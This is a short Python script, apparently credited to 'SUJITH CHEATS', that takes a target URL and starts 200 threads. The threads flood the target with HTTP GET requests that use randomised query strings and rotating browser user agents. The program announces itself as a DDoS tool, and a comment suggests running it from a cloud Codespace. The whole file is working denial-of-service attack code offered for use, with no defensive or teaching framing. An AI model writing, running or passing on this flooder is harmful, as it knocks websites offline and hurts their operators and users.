import socket
import random
import threading
import time
import requests
from urllib.parse import urlparse

target_url = input("Target URL (with http/https): ")
parsed = urlparse(target_url)
host = parsed.netloc
path = parsed.path if parsed.path else "/"
port = 443 if parsed.scheme == "https" else 80

user_agents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 14_0 like Mac OS X) AppleWebKit/605.1.15",
    "Mozilla/5.0 (Linux; Android 11; SM-G991B) AppleWebKit/537.36"
]

def http_flood():
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((host, port))
            if port == 443:
                import ssl
                s = ssl.wrap_socket(s)
            request = f"GET {path}?{random.randint(1,999999)} HTTP/1.1\r\nHost: {host}\r\nUser-Agent: {random.choice(user_agents)}\r\nAccept: */*\r\nConnection: keep-alive\r\n\r\n"
            s.send(request.encode())
            s.close()
        except:
            pass

# Start 200 threads — Codespace mein itna chalega, gadhe
for _ in range(200):
    t = threading.Thread(target=http_flood)
    t.daemon = True
    t.start()

print(f"[DEV BY - SUJITH CHEATS] DDoS started on {target_url}")
while True:
    time.sleep(10)
    print(f"[+] Packets sent... {threading.active_count()-1} threads running")
